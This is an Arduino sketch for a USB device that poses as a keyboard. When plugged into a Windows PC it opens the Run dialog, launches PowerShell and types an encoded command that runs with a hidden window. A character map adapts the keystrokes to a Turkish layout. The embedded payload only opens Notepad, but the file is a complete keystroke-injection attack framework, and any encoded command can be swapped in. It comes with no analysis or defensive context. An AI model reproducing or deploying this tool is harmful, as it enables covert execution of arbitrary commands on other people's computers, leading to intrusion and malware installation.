#include <Arduino.h>
#include <Keyboard.h>
#include <avr/pgmspace.h>

const char b64[] PROGMEM = "UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAG4AbwB0AGUAcABhAGQA";


void typeCharTR(char c) {
  switch (c) {
    case 'i':  Keyboard.write('\''); break;
    case 'I':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('i'); delay(15); Keyboard.releaseAll(); break;
    case '-':  Keyboard.write('=');  break;
    case '=':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('0'); delay(15); Keyboard.releaseAll(); break;
    case '/':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('7'); delay(15); Keyboard.releaseAll(); break;
    case '+':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('4'); delay(15); Keyboard.releaseAll(); break;
    case '$':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('4'); delay(15); Keyboard.releaseAll(); break;
    case '\'': Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('2'); delay(15); Keyboard.releaseAll(); break;
    case '.':  Keyboard.write('/');  break;
    case ',':  Keyboard.write('\\'); break;
    case ';':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('\\'); delay(15); Keyboard.releaseAll(); break;
    case ':':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('/');  delay(15); Keyboard.releaseAll(); break;
    case '(':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('8');  delay(15); Keyboard.releaseAll(); break;
    case ')':  Keyboard.press(KEY_LEFT_SHIFT); Keyboard.press('9');  delay(15); Keyboard.releaseAll(); break;
    case '{':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('7');  delay(15); Keyboard.releaseAll(); break;
    case '}':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('0');  delay(15); Keyboard.releaseAll(); break;
    case '[':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('8');  delay(15); Keyboard.releaseAll(); break;
    case ']':  Keyboard.press(KEY_RIGHT_ALT);  Keyboard.press('9');  delay(15); Keyboard.releaseAll(); break;
    default:   Keyboard.write(c); break;
  }
  delay(10);
}

void typeStringTR(const char* str) {
  while (*str) { typeCharTR(*str++); }
}

void pressEnter() {
  Keyboard.write(KEY_RETURN);
  delay(800);
}

void setup() {
  delay(4000);
  Keyboard.begin();

  Keyboard.press(KEY_LEFT_GUI);
  delay(100);
  Keyboard.press('r');
  delay(200);
  Keyboard.releaseAll();
  delay(800);

  typeStringTR("powershell");
  pressEnter();
  delay(3500);

  typeStringTR("powershell -noP -sta -w 1 -enc ");
  for (unsigned int i = 0; i < sizeof(b64) - 1; i++) {
    typeCharTR((char)pgm_read_byte_near(b64 + i));
  }
  pressEnter();

  Keyboard.end();
}

void loop() {}
